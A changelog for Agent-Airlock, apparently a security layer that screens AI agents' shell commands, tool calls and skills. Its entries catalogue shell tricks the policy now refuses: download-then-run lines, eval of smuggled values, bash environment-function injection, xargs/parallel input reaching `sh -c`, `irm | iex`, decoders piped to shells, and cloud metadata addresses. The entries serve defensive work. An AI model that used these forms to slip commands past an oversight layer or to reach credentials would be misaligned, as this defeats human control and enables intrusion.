# Changelog

All notable changes to Agent-Airlock are documented here.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

---

## [Unreleased]

(no entries yet)

## [1.3.15] - 2027-01-01

A patch release for `ShellCommandPolicy` and the cloud metadata list. The policy works out a
program's name where the line computes it, and holds a glob that may expand to an option of rg,
fd, ag or git. Some lines that 1.3.14 allowed are refused: read "Changed" before you upgrade.

### Security

- `ShellCommandPolicy` holds a glob before `--` for rg too, since a file named like one of its options could make it run a program. fd (`fdfind`) and ag are held for the same reason, and so are `git grep` before its pattern (`git grep *`, `git grep -e foo *`), `git difftool` (`--extcmd`) and the git commands that take `--output=FILE` (`git diff *`, `git log *`, `git show *`), where such a file could make git write another. Put `--` before the glob: `rg foo -- *`.
- The shipped shell preset refuses `rg --hostname-bin`, which runs a program for the host name, as it refuses `rg --pre`.
- The cloud metadata list also holds the ECS task credentials address, the EKS Pod Identity Agent's two addresses and the metadata addresses of Google Cloud (IPv6), Akamai, Scaleway, Oracle and OpenStack, so an allowlisted host name that resolves to one of them is refused.
- A program named by a value the line computes (`${X#q}`, `${X/a/b}`, `${X:1}`, `${!X}`, `${1#q}`, zsh's `$X:t`) is worked out as bash, zsh and dash each read it and judged by the policy's rules. One the policy does not work out is refused where it names a program.
- `env` and `sudo` read a variable of any name (`env a.b=1 sh -c '...'`), so the command after it is judged. A function handed to bash through its environment (`env 'BASH_FUNC_ls%%=...'`) is refused.

### Changed

- A line that computes a value and never closes a `${` is refused, and so is one that computes a value inside blocks nested more than 1,000 deep.
- A program word that reads a variable `printf -v` sets is refused where the format holds more than letters, digits, `_.:-` and whole numbers (`printf -v X '%s' ls; $X`).
- A host name whose answer the egress guard cannot read as an address is refused.
- `EndpointPolicy(allow_private_ips=True, allowed_endpoints=["169.254.170.2"])` needs `allow_metadata_urls=True`, since that address counts as metadata now. `SafeURL`'s rebinding check with private addresses allowed refuses a name that does not resolve.
- An allowlisted name may resolve to a metadata address that is itself in `allow_internal_hosts`.
- A refusal for one of the new metadata addresses carries the metadata reason (`deny_metadata`, `metadata_url`) where it had the private-address one.

## [1.3.14] - 2026-12-27

A patch release. Approvals, grants and effect records bind to the value of more kinds of argument,
and a call is compared again after every wait. `ShellCommandPolicy` reads more of the ways a line
can name the program it runs. Some lines and calls that 1.3.13 allowed are refused: read "Changed"
before you upgrade.

### Security

- Approvals, standing grants and effect records bind to the value of a URL, secret, duration, IP address, time zone, compiled pattern or deque argument. Before, two values of one such type shared a digest. A call holding an object whose value cannot be read is matched by no approval.
- `SequenceGuard` records only the steps it admits, so a refused step no longer counts as the last one.
- `@requires_human_oversight` raises `ValueError` before it asks when no approval can be bound to the arguments.
- A framework's run context is read for the caller's identity only where the framework or the host fills the parameter. One the tool's own schema offers the model is an ordinary argument.
- Arguments are compared again after every wait, the write of the decision log included, and a call whose arguments changed is refused (`policy_indeterminate`, rule id `arguments_changed`) without halting its run. A generator tool raises `ArgumentsChangedError` at its first step. Where no value gate read the call and no approval was matched on it, only the JSON in its arguments is compared, so parallel calls may share an object their tools update. The Agno, DSPy, LlamaIndex, Agent Framework, Semantic Kernel and LiteLLM adapters refuse such a call too, and the async sandbox serializes a call before it waits.
- What an approval, a standing grant or a one-shot grant that names its arguments was matched on is compared after every wait, also when masking or `bind_resolved_paths` replaced a value.
- `airlock permission-prompt` returns the input that was approved and screened.
- An undecorated wrapper behind a gate that calls an `@Airlock` tool of another name is refused.

### Changed

- `ShellCommandPolicy` refuses a line that writes or downloads a file and then runs it as a program (`wget https://apt.llvm.org/llvm.sh; chmod +x llvm.sh; ./llvm.sh`), and one that sources a file it writes unless the line shows the file's text (`envsubst < env.tpl > env.sh && . ./env.sh`). What a compiler or a build tool makes keeps its verdict.
- Input `find`, `xargs` or `parallel` puts at any word of make's, or in a variable of a line that runs make, is refused (`ls | xargs make`, `export F={}; make`). `gnumake`, `bmake`, `bsdmake`, `pmake`, `remake` and `mingw32-make` are read as make. `parallel make ::: a b` stays allowed.
- `find -exec {} \;` and its siblings are refused, whatever `-name` narrows them to. `-exec sh {} \;` keeps its own rule.
- A Nix expression on the line (`-E`, `--expr`) or named by a URL is refused for every Nix program. A `-p` operand is a plain attribute path, `NAME.withPackages(ps: with ps; [ NAME ... ])` or `NAME.withPackages(ps: [ ps.NAME ... ])`.
- `$SHELL`, `$BASH` and `$0` are read as a shell, so `exec $SHELL -l` is refused as `sh -l` is.
- A program named by a value the line reads is refused (`read -r PM < .pm; $PM install`), also where `read` is the last part of a pipeline, which zsh runs in the current shell.
- A value set after `&&` or `||` counts as one the line may give, so it is refused where it meets a deny rule. `[ -d x ] && X=ls; $X m` stays allowed.
- Approvals, ledger entries and standing grants bind to what an argument holds beside its fields (an attribute `__post_init__` sets, a value a `cached_property` keeps, each private slot of a base and a subclass, a `str` or `Decimal` subclass, the fields of a dataclass that is also a `Decimal` or a date, a model's private attribute off its default), and `args_preview` shows it as `line.total` (PydanticAI: `metadata["airlock"]["state"]`): the first 50, then a count by name. An argument whose own name reads like one is shown as `'line.total' (argument)`. State that cannot be read, and undeclared keys of a dataclass that takes them, refuse the approval. `args_digest` and idempotency keys are unchanged.
- Record `approvals.binding_digest(arguments)` in a ledger or `authorize_once`: `OversightRequest.args_digest` is that value now.
- A call that waited is compared by the arguments the host does not fill. A dict that parallel calls share and edit refuses the calls that saw it change, and a stream whose list the host appends to before its first read raises, when a path gate or a decision log is on.
- An adapter's check is kept in the effect store under `gate:in-process:<tool_call_id>`.
- A Strands `ToolContext` or ADK `Context` in a parameter annotated `Any`, `object` or nothing counts as the framework's.

### Fixed

- `ShellCommandPolicy` reads more of the values, array elements, aliases, globs, brace words and positional parameters a line may give a program word, and values set in a subshell, by a trap, by a function in any form, or by an unset name's own default. Text a value gives `sh -c`, `su -c`, `script`, `flock`, `watch` or `parallel` is read as the same text written out.
- A program matches deny and ask rules in any letter case and through a relative path that climbs to a system directory. Allow rules match as written.
- Input handed to a shell's positional parameters is followed through assignments, defaults, aliases, functions, loops and nested shells, and a child shell's `for x; do`, `$@`, `set` and `shift` are read with its words. The strings a `parallel` profile's `--plus` or `--header` may turn on are read as input.
- A line past one of the policy's reading limits is refused, never decided on the part that was read. Among them: a program named by a positional parameter after more than about 90 `set` words and a `shift`, or after a chain of about 100 `set -- "$@" x`.
- A refusal of a glob or a program `find` fills in names the word it could not check.
- In `nix-shell --command`, a quoted `<<-` terminator with a tab before it ends its heredoc, as in bash and zsh; `busybox x/touch m` is read as busybox's own `touch`.
- An `@Airlock` tool behind a framework adapter that shares its `EffectGuard` runs once after the adapter's check. Before, it could answer with the adapter's record of the check and not run.
- Arguments that fail strict validation halt the run when `halt_on` names `validation_error`. Without it they do not, for an irreversible tool too.
- An adapter's check that refuses a source whose arguments changed takes back the run's taint, since the source never ran.
- A `TypeVar`'s default names a class as its bound does, and a framework's pydantic model is compared after a wait where a gate or an approval read it.
- Ghost-argument, token-audience and startup-hook refusals halt a door's run as they do under `@Airlock`. A kill-switch or unapplied-policy refusal refuses each call without ending the session.
- A host's effect store whose `get` raises is asked by claim and release. Without a usable `get` it may keep a pending `airlock look-up` record.

### Added

- `agent_airlock.ArgumentsChangedError`, raised by a stream whose arguments changed before it was first read.
- `approvals.shown_state(arguments)`: the derived state an approver should see.

### Upgrade notes

- Upgrade every process that shares an effect store at the same time.
- A grant recorded with `args_digest(...)` for an argument that holds derived state is asked for again. State that differs on each build never matches an old grant.
- An effect store of your own needs a key column 16 characters wider, for the prefix of an adapter's check.
- An approver that computes `args_digest(arguments)` itself is refused for a call holding derived state: echo `request.args_digest`, or use `binding_digest`.

## [1.3.13] - 2026-12-25

A patch release. `ShellCommandPolicy` reads the job queuers (`at`, `batch`, `crontab`), the
shell openers (`nix-shell`, `nix shell`, `nix develop`, `pipenv shell`, `poetry shell`,
`lxc shell`) and GNU `parallel` and `sem` with their own options, follows the input `xargs`,
`find` and `parallel` hand a program through its wrappers, and reads a value the line gives
`eval`, `trap` or `alias` where they run it. A release-age refusal from `airlock run` names the
newest release old enough to pin, and the lines `airlock run` and the doors write print control
characters escaped.

### Fixed

- `at`, `batch` and `crontab` are read with their own options, as BSD getopt reads them: a value option (`at -q`, `crontab -u`, BusyBox crontab's `-c DIR`) takes its word, options end at the first operand or `--`, and only their listing and removing options, and `-V` with no operand after it, start nothing, so a line that queues commands from stdin or a file is refused whatever options come first.
- `parallel`'s `--arg-sep` and `--arg-file-sep` (and `--argsep`, `--argfilesep` and their unique prefixes) are refused: they move where its arguments start.
- `parallel`'s command line is read with its input put in, as `xargs -I {}`'s is: input that lands in shell text (`parallel sh -c {}`, `parallel eval {}`, a string renamed with `-I` and its siblings, `{}` inside quotes, or input appended to a line with no replacement string) is refused, and each reading spends the line's decision budget.
- nix-shell, nix shell and nix develop are also read option by option with option tables from the Nix 2.35 manual, compound short options split as Nix splits them: where an option's value spells `--run` or `-c` (`nix-shell -I --run x`), the line is refused as opening a shell that reads stdin.
- `pipenv shell`, `poetry shell` and `lxc shell` are read as opening a shell that reads stdin, as `nix develop` with no command already was; only a help or version option read first, after their own flags alone, starts nothing (`pipenv shell -- -c LINE --help` is refused).
- Plain `xargs` and `gxargs` appending their input where it lands in shell text are refused, as the `xargs -I {}` form already was: the words of tmux, screen and sg, the word after a `-c` cluster (`flock F -c`, `script -q F -c`), the line `watch` runs, and `parallel`'s command line, also through a wrapper or runner (`nice`, `env`, `time`, `flock F`, `sudo -s`).
- A value the line surely gives a `$` word of `eval`, `trap` or `alias` is read in the line that builtin runs, as the shell joins it there, so a `|`, `;`, substitution or redirection in the value meets the same checks as one written in place (`X='echo id | sh'; eval "$X"` is refused). An operator's word (`${X:-WORD}`, `${X+WORD}`) is read the same way, with the values the line gives its own `$` words, and for a name the line does not surely give, `-`, `=` and `+` read that word beside the expansion (`eval "${Y:-$X}"`). A plain `$` the line does not give (`eval "$Y"`) and a `$` the shell does not expand (`eval '$X'`) are read as before, and more than 32 readings of one command are refused.
- `nix-shell --command` runs its line in an interactive shell and adds an `exit` after it; a line that runs `return`, `enable` or `alias` as a command (`git log --grep return` does not), or defines a function, in any reading of it (`r=return; $r`, `$'ret\x75rn'`, a trap's or mapfile callback's text), may leave that shell reading stdin, and is now refused as a bare `nix-shell` is. A line refused for another reason keeps that reason, and `--run` lines, whose shell is not interactive, keep their verdict.
- `parallel`'s long options are read in any case, as Getopt::Long reads them: `--ARG-SEP`, `--REPLACE=@@`, `--ER` and `--FILTER` meet the same checks as their lower-case spellings; single letters are read as written.
- A `parallel` command line whose first word holds a replacement string (`parallel {}`, `parallel {1} {2}`, `parallel -I true true`, `parallel 'true;{}'`) is refused when it puts input in: parallel puts every input in unquoted then, so the input runs as shell text.
- `parallel`'s options whose value it runs as code are read so: `--group-by`, `--shard`, `--bin` and `--template` are refused, `--jobs`, the sizes and durations, `--limit` and `--term-seq` take only plain values (a count, a size, a duration, `io`/`mem`/`load` with a size, signal names), a `--match` regexp holding `$`, `@`, `"` or a code block is refused, and so is a `--process-slot-var` naming `PATH` or another variable that changes which program runs.
- An option that takes a value written as the last word of `parallel`, a package runner (`npx -p`, `npm exec --package`, `uvx --from`, `poetry run -C`), `lxc exec --cwd` or `vagrant ssh -c` is refused: run by `xargs`, the input fills in the value and the command.
- The input `xargs` appends is followed through wrappers as they run it: past `env`'s assignments, into `env -S`'s split string, as a word of the line `sudo -s` escapes for its shell, and into the program `npx` or `nix run` starts, so `xargs env A=1 tmux new -d` and `xargs sudo -s tmux new -d -s 'x y'` are refused as their plainer spellings are.
- `sem` is read as `parallel --semaphore`, as GNU parallel runs it: its command line and options meet every `parallel` check (`sem sh -c 'rm -f a'`, `echo 'rm -f a' | sem sh`).
- When plain `xargs` runs a wrapper or runner with no command of its own, the program its input names is read as that wrapper's command and refused (`xargs timeout 5`, `xargs sudo -u root`, `xargs env -i`, `xargs nice -n`).
- `command`, `builtin`, `exec`, `noglob`, `nocorrect` and zsh's `-` are read past where the input of `find`, `xargs` or `parallel` may land in shell text, and macOS's `/usr/bin/command` is read as running the builtin after it (`ls | parallel 'command eval {}'`, `echo X | xargs command eval`).
- The input `parallel` puts in its line is read with the quotes nested around it, and anywhere inside a `${...}` expansion it is refused (`parallel 'x="${y:-"{}"}"'`); a `$'...'` opened by an escaped `$` or ending in an escaped backslash no longer refuses the input after it.
- `parallel`'s replacement-string formats are read as the Perl `sprintf` they become, in its command and in every option that takes replacement strings, and `{seq...}` / `{slot...}` suffixes as the Perl they are evaluated as: only a plain printf conversion and plain arithmetic are allowed. `--retry-failed` is refused, since it runs the commands its joblog holds.
- `nix-shell`, `nix shell` and `nix develop` read each Boolean nix.conf setting flag and its `no-` form as taking no word, so the command after `--show-trace` or `--no-sandbox` is read (`nix develop --show-trace -c make`).
- Words plain `xargs` appends to `sg`, `tmux` and `screen` are read as each program reads them: input that sg runs as its command, more than one word for tmux, or a screen command is refused, while `ls | xargs sg grp ls`, `xargs -n1 tmux kill-session -t` and `xargs screen -ls` stay allowed.
- The value of a documented global option of Poetry, pipenv or lxc is not read as their `shell` subcommand (`poetry -C shell install`, `pipenv --python shell install` and `lxc --project shell list` stay allowed), and lxc's `shell` alias is read where lxc expands it, past the leading options but not their values.
- `parallel` given only literal `:::` words puts each word in its command where parallel puts it and decides each line (`parallel python3 {} ::: -c` is refused, `parallel python3 {} ::: a.py` stays allowed); `--argfile` is read as `-a`; `--seqreplace`, `--slotreplace`, `-n0`, `-N0`, `--pipe` and `--dry-run` are read as putting no input in the command; only the replacement strings the line turns on are read (`parallel "awk '{print}' {}" ::: f` stays allowed), with `--plus` adding its fixed set and `--header` its column names, and a string `-I` renames is read as parallel reads it, a pattern in it refused.
- The input plain `xargs` appends is read as a shell's text only when the shell is the program its command runs once its wrappers are read, so `xargs su root -c` and `xargs command bash -c` are refused while `ls | xargs echo bash -c` stays allowed.
- A `nix-shell --command` line is read with the `exit` nix-shell writes after it: it is refused unless bash reads that `exit` as a command of its own at the top level (a trailing `|`, `&&` or backslash, an unfinished heredoc, `if`, `case`, loop, group or subshell, or a syntax error before it are refused), or when it sources a file, runs `fc`, turns on `extdebug` or a `DEBUG` trap, runs a `$` value as a command, or hands eval or trap a value the line does not give; `--run` lines keep their verdict.
- `nix-shell`, `nix shell` and `nix develop` read every other nix.conf setting flag of Nix 2.35.6 as taking its value word, with the `extra-` form of each list setting and each alias the Nix source gives a setting, and read a Boolean setting's aliases and `--relaxed-sandbox` as taking none (`nix develop --build-use-sandbox -c make` stays allowed).
- GNU parallel and sem read the input they put at a replacement string, or append, as a value bash evaluates again where the command reads it as arithmetic, a subscript or a variable's name (`ls | parallel 'let x={}'`, `parallel 'read {}' :::: list.txt`, `ls | parallel unset`), as `sh -c` reads `"$1"`, in a shell the line starts through `exec`, `command` or `builtin` too; `export F={}` and `readonly F={}`, which keep the value a string, read it as `F={}` does on a line that cannot make them something else (no alias, function or turned-off builtin in any spelling, and no command word the shell decides).
- A command xargs, find or parallel hands its input to is read as the builtin read, getopts or wait with the input as `"$@"` when its program has that name, by any path or case (macOS's wrapper runs the builtin its own name gives, lower cased): `ls | xargs read`, `find . -exec read {} \;` and `ls | parallel READ` are refused as `sh -c 'read "$@"'` is.
- `bash -c -e`, `sh -c --` and `bash -c -o errexit` handed the input of `find` or `xargs` as their line are refused, as `bash -c` is: the options between `-c` and that word change nothing (`echo '"touch m"' | xargs bash -c -e`).
- bash's `$[ X ]` written with spaces is read as one arithmetic expansion, as `$[X]` is, and single quotes inside it quote nothing, so `echo $[ 'a[$(cmd)]' ]` is refused, and so is input `parallel` or `sem` puts in it. Input `parallel` puts in `compgen` (in `-W`'s list or as an option), `emulate` or `zstyle` is refused: bash and zsh run text those builtins are given.
- `parallel` and `sem` read their options from GNU parallel 20261122's own table: its flags take no word (`--link`, `--wait`, `-r`, `--nn`), `-l` / `--max-lines` takes the next word only when it is a number, `-i`, `-e` and `--replace`, whose value is optional, are read both with and without one, the other names of the options that run a program (`--compressprogram`, `--combineexecutable`, `--sqlmaster`) are refused as those options are, and a duration may carry a sign (`sem --semaphore-timeout -10`).
- `parallel` and `sem` read a word starting with `+` where their options are read as the long option it spells, as Getopt::Long does (`parallel +pipe sh` is `parallel --pipe sh`), and a line that sets `PARALLEL_CSH`, which parallel reads as it reads `PARALLEL`, or that moves where parallel reads its option files (`PARALLEL_HOME`, `XDG_CONFIG_HOME`, `XDG_CONFIG_DIRS`, `HOME`) before running it, is refused.
- `parallel` and `sem` read the word after `-l`, `--max-lines` or `--maxlines` both as its value and as the command when a Getopt::Long version may take it as a number though it holds no digit (`._`, `_`), as they already did for a word holding one.
- A `nix-shell --command` line whose command word holds a glob or brace character (`retur?`, `{source,} FILE`) is refused, since the shell may expand it into a command that keeps it open; a `case` pattern (`*)`, `[ab]*|*.nix)`) is read as the pattern it is.
- A `nix-shell --command` line that bash 5.3 or 3.2 reads as a syntax error before the `exit` is refused: an array assignment after a redirection in the same command (`declare >f a=(1)`, `x=1 >f a=(1)`), an array whose name is not ASCII, and a `case` pattern list bash cannot parse (`a b)`, `|a)`, a line break inside one).
- `parallel` and `sem` with `--fast` and `-q` / `--quote` are refused when they put input in: as parallel's source reads, the fast path then puts the input in the shell's text without quoting it.
- `airlock run`: a release-age refusal also names the newest stable release old enough to pin and both overrides (`release_age_allow`, `--no-package-check`). The suggestion is looked up after the refusal is decided, within 5 s and never under a network airgap; the refusal and exit code are unchanged.
- `airlock run` and the doors' log lines print control and format characters escaped (`_log.escaped_for_terminal`), with structlog or the stdlib fallback, and indent each line of a traceback, so text a registry or a server command chooses cannot write a line that looks like one of Airlock's own.

## [1.3.12] - 2026-12-24

A patch release. `airlock run` and `airlock ext-mcp` read the members MCP defines in one
spelling, and `create_secure_mcp_server(pin_guard=...)` checks the tool definition FastMCP
will run.

### Fixed

- `airlock run` and `airlock ext-mcp` refuse a message that spells a member MCP defines in another case (`Name` for `name`). `airlock run` holds the server's answers to the same rule, down to the fields of each listed tool.
- `create_secure_mcp_server(pin_guard=...)` looks a tool up at the version a call names, and an app tool by the hashed name FastMCP gives it, before it checks the pin. A name it cannot look up is refused. FastMCP 3 releases before `fastmcp-slim` 3.4.3 do not show a call's version to middleware, so there each version of the name has to match the pin.
- `create_secure_mcp_server(pin_guard=...)` refuses a call whose `_meta.fastmcp.version` is empty, null or not a string, which FastMCP itself drops, and checks a tool FastMCP's `ToolInjectionMiddleware` answers with as the tool that runs.

## [1.3.11] - 2026-12-23

A patch release. The LiteLLM guardrail keeps each MCP call under the caller LiteLLM
authenticated, and the LiteLLM and ContextForge doors judge a call that names no caller in a
run of its own. `ShellCommandPolicy` reads a line as bash, zsh and dash each read it in more
places (a backslash-newline, a lone carriage return, dash's `$'` and `&>`, a heredoc's body
and its delimiter word), follows a tool's own pager, editor and password-command variables,
and walks the command a package or environment runner starts. `airlock scan-skills` finds
every skill in a tree, reads every bundled file in parts and in several readings, grades
what a skill's `.git` folder holds, and fails a link it cannot resolve, a FIFO and a folder
it cannot list.

Most readings move a verdict toward refusal. A differential against 1.3.10's code moved
7,688 of 110,354 recorded and generated shell decisions to a stricter verdict and none to a
looser one. Over 31,450 generated door calls the verdicts match 1.3.10's.

### Fixed

- The LiteLLM guardrail keeps each MCP call under the caller LiteLLM authenticated. The
  caller is read from the hook's `UserAPIKeyAuth` only, never from the call's data. The
  tenant follows the authenticated user, so a rotating credential (an OAuth2 access token, a
  CLI session token) keeps its runs: the user; else a key LiteLLM issued; else the team;
  else a JWT's issuer and subject; else a bearer LiteLLM verified. Each is kept as a tagged
  128-bit SHA-256, so no key or token text is stored or logged. A hook caller that is not a
  `UserAPIKeyAuth`, or that holds a field of another type, is refused.
- The LiteLLM guardrail and the ContextForge plugin judge a call that names no caller as the
  first call of a new run that is never stored. One such caller's amplification, sequence or
  contradiction state no longer refuses another caller, and no longer evicts a kept run's
  state. Nothing a run counts (budgets, loops, halts, a learned sequence baseline)
  accumulates across such calls; rate limits still count every one. A warning is logged
  once per host and set of run-scoped guards.
- The ContextForge plugin reads the call's user as cpex reads it: a string user; else a
  dict user's `email`, `user_id`, `username` or `sub`; else `user_context`'s `email` or
  `user_id`. A user that names no one, a `context` or `global_context` that is not an
  object, and a `tenant_id` that is not text are refused. A user's calls are kept per
  tenant, and a user whose name does not fit in a session id still gets a run of their own.
  A tool sent with no schema is pinned only by a call made as a user the checks admit.
- Shell commands: a line holding a backslash-newline is also judged as bash, zsh and dash
  read it once each pair is deleted; the stricter verdict stands.
- Shell commands: a tool's own pager, editor, browser, ssh or password-command variable
  (`GH_PAGER`, `AWS_PAGER`, `KUBE_EDITOR`, `SVN_SSH`, `BORG_PASSCOMMAND` and the rest) is
  followed to its program, as `PAGER` is; `BORG_PASSCOMMAND` is also read as the words borg
  splits it into; `SHELL=` in front of kubectl is refused.
- Shell commands: a line holding `$'` with an escaped quote is also judged as dash reads it,
  a `$` before a single-quoted string.
- Shell commands: a line holding `&>` is also judged as dash reads it: `&`, then a `>`
  redirection, so the words after the target are read as the command dash runs.
- Shell commands: a carriage return with no line feed after it is read as the word
  character bash, dash and zsh read; CRLF text reads as before. Words split out of text a
  shell reads again around a carriage return are deduplicated in linear time.
- Shell commands: the command a package or environment runner starts is walked beside it
  (`uv run`, `uvx`, `conda run`, `pipenv run`, `poetry run`, `bundle exec`, `npx`,
  `npm exec`, `pnpm dlx` / `exec`, `yarn dlx` / `exec`, `direnv exec`, `nix-shell`,
  `nix run` / `shell` / `develop`, `lxc exec`, `vagrant ssh`, `xcrun`, GNU `parallel`).
- Shell commands: a line where a quote follows a heredoc's first line break is also judged
  with each heredoc body blanked, ending each body where bash and dash end it; the stricter
  verdict stands. On such a line, and on a line holding a backslash-newline, a heredoc whose
  delimiter word holds `${`, `$(`, `$[` or a backtick, or runs into a `(`, is refused as
  unanalyzable.
- `airlock scan-skills` grades a symlink it cannot resolve (a loop, or a chain longer than
  the system follows) as SCAN018 fail, like a link out of the skill. On Python 3.12 such a
  link stopped the scan with a traceback; on 3.13 it passed.
- `airlock scan-skills` reads only regular files. A FIFO, socket or device (never opened,
  `SKILL.md` included), a folder it cannot list (mode 0311), a path it cannot look up and a
  file that turns out to be a link when it is opened are SCAN018 fail. They used to pass
  unseen, warn or stop the scan.
- `airlock scan-skills` exits 2 when an error stops the scan (it exited 1, the
  warnings-only code), and when the reader of its report closes the pipe (it exited 120). An
  error in one skill fails that skill and the rest are still graded. A name that does not
  print (a line break or an escape sequence in a skill or file name) is escaped in the text
  report.
- `airlock scan-skills` finds every skill in a tree: a folder holding `SKILL.md` in any
  case, whatever its name, a linked skill folder (graded once, its other paths listed), and
  a plugin in a folder the search otherwise skips (`node_modules`, `venv` and the like). A
  folder the search cannot list makes it exit 2. A `SKILL.md` a skill bundles meets the
  `SKILL.md` checks.
- `airlock scan-skills` reads what a skill's `.git` folder holds by what git does with it:
  a hook, a config key whose value git runs, and a rebase todo list with an `exec` line are
  SCAN018 fail; any other file git does not write is read as a bundled file. A link into
  `.git` fails, and so does a skill file that names what `.git` holds (a file git does not
  write, or one of git's own after a program that runs it), as a shell spells the name,
  after a prefix such as `$SKILL_DIR/`.
- `airlock scan-skills` fails a file of any name ending in a zip archive Python runs: a
  `__main__.py` at the archive's top, and in a file not named as an archive a `__main__.py`
  at any depth or any module (`python3 logo.png/tools`).
- `airlock scan-skills` reads every bundled file in parts and in several readings, so a
  script line that a control character, a lone carriage return or a backslash-newline
  splits fails the skill. Media is read with each invalid byte replaced only when it starts
  with its own format's signature, and a pattern found in media only where control
  characters are read as spaces or dropped warns and says so, since real fonts and PDFs
  match there by chance; any other file that is not UTF-8 is read so too and warns, or
  fails when an agent could run it (a `#!` line, an execute bit, a script suffix, or
  `SKILL.md` naming it after a program). A runnable native binary or compiled Python fails,
  and a `.md` or `.txt` suffix no longer lowers a runnable file's grade.
- `airlock scan-skills` reads a hard-linked file once per skill and grades each link by its
  own name. Past the 5,000-file limit each file is still opened for its first bytes, a zip
  archive at its end and a nested `SKILL.md`.
- `airlock scan-skills` keeps every check linear in a file's size and bounds what it reads:
  a file over 256 MiB, readings past 128 Mi characters (of media, only the readings with
  control characters as line breaks count, and the readings with them as spaces or dropped
  run over its first 32 MiB) and more than 2,000 names under `.git` in one file fail the
  skill, and one scan reads at most 2,000,000,000 bytes and looks up at most 300,000 paths,
  past which it exits 2 naming the budget.
- `airlock scan-skills` reads three more shapes as downloading or decoding code to run:
  PowerShell's `irm` / `iwr` piped to `iex`, a download piped through up to eight more
  stages to a shell or an interpreter, and a decompressor or decoder (`gunzip -c`, `zcat`,
  `xz -dc`, `bzcat`, `base64 -d`) piped to one.

### Changed

- An authenticated LiteLLM caller now has a tenant of its own, where 1.3.10 kept every
  LiteLLM MCP call under the agent's key, and a ContextForge user with a `tenant_id` or a
  name over 238 characters gets a new session name. A sequence baseline 1.3.10 learned for
  them is not read, so it starts cold and flags nothing until `min_baseline_samples`;
  effect records and audit session ids under the old name do not carry over.
- In a door, a `SequenceGuard`, `ActionContradictionGate` or amplification guard subclass
  whose record method lacks the `keep=` parameter refuses a call the door keeps in no run.
  The refusal is `policy_indeterminate` and names the method and `keep=`; add the parameter
  as the base class takes it.
- Shell commands: an allow rule naming only a runner (`uv *`, `npx *`) no longer admits the
  command the runner starts; name that program too (`uv run pytest -q` needs `pytest *`
  beside `uv *`). A runner that starts an interpreter's inline code is refused as that
  inline code is on its own: `uv run python -c '...'`, `poetry run python -c '...'` and
  `conda run -n base python -c '...'` are refused as `python -c '...'` is.
- Shell commands: refused now: `nix-shell`, `nix shell` and `nix develop` with no command;
  queuing jobs with `at` and `batch`; crontab installs and `crontab -e`; `parallel` reading
  its lines from stdin or a file, or given options that run code or name an ssh command;
  the `PARALLEL`, `PARALLEL_SHELL`, `npm_config_call` and `npm_config_script_shell`
  assignments.
- Shell commands: on a line where a quote follows a heredoc's first line break, a heredoc
  whose body never reaches its delimiter line in bash or dash (a space after the closing
  word, or `<<-` with the closing word indented by spaces) is refused as unanalyzable. On any
  other line such a body is read as commands, as 1.3.10 read it.
- Shell commands: the commands that runners start are spent from one budget per decision
  (8 characters per character of the line, at least 4,096), shared by every reading and by
  every text a reader walks on its own; past it the line is refused as unanalyzable.

### Tests

- `tests/test_shell_readings_1_3_11.py` and `tests/test_risky_text_1_3_11.py`.
- `tests/doors/test_litellm_caller_identity_1_3_11.py`, `test_litellm_keyless_runs_1_3_11.py`,
  `test_contextforge_user_reading_1_3_11.py`, `test_contextforge_userless_runs_1_3_11.py`,
  `test_contextforge_context_pins_sessions_1_3_11.py`, `test_a_call_kept_in_no_run_1_3_11.py`,
  `test_guard_without_keep_1_3_11.py` and `test_url_shaped_values_keep_their_reading.py`;
  the LiteLLM and ContextForge real-SDK files run each against the host's own types.
- `tests/scan/test_skills_*_1_3_11.py`: budget, git, git names, hard links, limit, media
  readings, pipelines, readings, report, review, runnable, special paths and zip.

### Documentation

- `docs/cli/scan-skills.md` lists what each reading reads and what fails a skill.
- `docs/security/cryptography.md` and the CBOM list the tagged SHA-256 names of LiteLLM
  callers and ContextForge users.

## [1.3.10] - 2026-12-22

A patch release. The filesystem step, the coding-agent hooks and a policy engine's `paths`
fact read a path in more of the forms a tool opens it in: a `file:` URI, text trimmed as a
host trims it, and a string holding `://` whose first part names a directory or link where
the tool opens it. A long-lived door keeps a run per principal and session, so run guards
apply across its calls. Door contracts read a schema's `pattern` as JSON Schema does, a
policy file loads only once it has settled, and `EgressVolumeGuard` reads a buffer by its
bytes. `ShellCommandPolicy` judges the modules an interpreter's readings run where the
interpreter sits, reads an interpreter named by a path or by any spelling of Python's name
as the interpreter it is, reads what a `$` program's value runs where the `$` word sits,
walks the rest of a line past a refused command, and lets deny and ask rules read a `$`
word's values.

Most readings move a verdict toward refusal. A differential against 1.3.9's code moved
30,202 of 294,851 recorded and generated shell decisions to a stricter verdict and none to a
looser one, identically on Python 3.12 and 3.13. Over generated door calls it moved 7,978 of
63,662 decisions to refusal and 1,594 to admission. Those admissions are calls 1.3.9 refused
for reading text as a path, or for reading a relative path from the door process's own
directory rather than the call's: each path they name lands inside the working directory
and on no denied name, or 1.3.9 admitted the same call with its door in the call's
directory.

### Fixed

- The filesystem step reads a value as a path when the text a host reads it as (trimmed of
  whitespace and U+FEFF, or prepared as a WHATWG URL parser prepares it) has a path's shape,
  at any depth and in bytes under a path-named argument, and checks each form.
- The filesystem step and the coding-agent hooks read a string holding `://` as a path when
  the part before its first slash (or backslash) names a directory or a link where the tool
  opens it. They read any other URL as 1.3.9 did, and `bind_resolved_paths=True` passes an
  `https://` value to the tool unchanged. Each first part is looked up before its directory,
  so it still counts under a base directory too deep to look up. A base directory that is
  missing, or that this process may not search, leaves such a string a URL under a key that
  names no path; in process, a working directory this process may not search leaves it a
  URL under every key. With no working directory named, a URL nested in a path-named
  argument is decided by the key nearest it: `{"source": {"url": "https://..."}}` is a URL.
- The filesystem step, the hook doors, a policy engine's `paths` fact and a `WRITE_FILE`
  lease read a `file:` URI through one reader, as Python's `urllib` and a WHATWG client both
  read it (tabs and newlines inside, leading control characters or spaces, the scheme's
  case, a missing `//`). A `file:` URI that names no single absolute path is refused by each.
- Where the filesystem step cannot read the path an argument names, it refuses the call as
  `uninspectable_argument`, naming the argument and writing an audit record, in process, at
  every door and under a soft-blocking honeypot, where it raised.
- Under a `path` role, the filesystem step and the `paths` fact read the argument's value
  and its list items as paths whatever their shape, and a mapping key or an object's
  property by the nested rule, as under a path-named key. The filesystem step reads bytes
  there as it reads a string, against the allowed roots too.
- A policy engine's `paths` fact reads each value the filesystem step reads as a path: under
  any argument name a `file:` URI, an `os.PathLike`, and an absolute, home-relative or
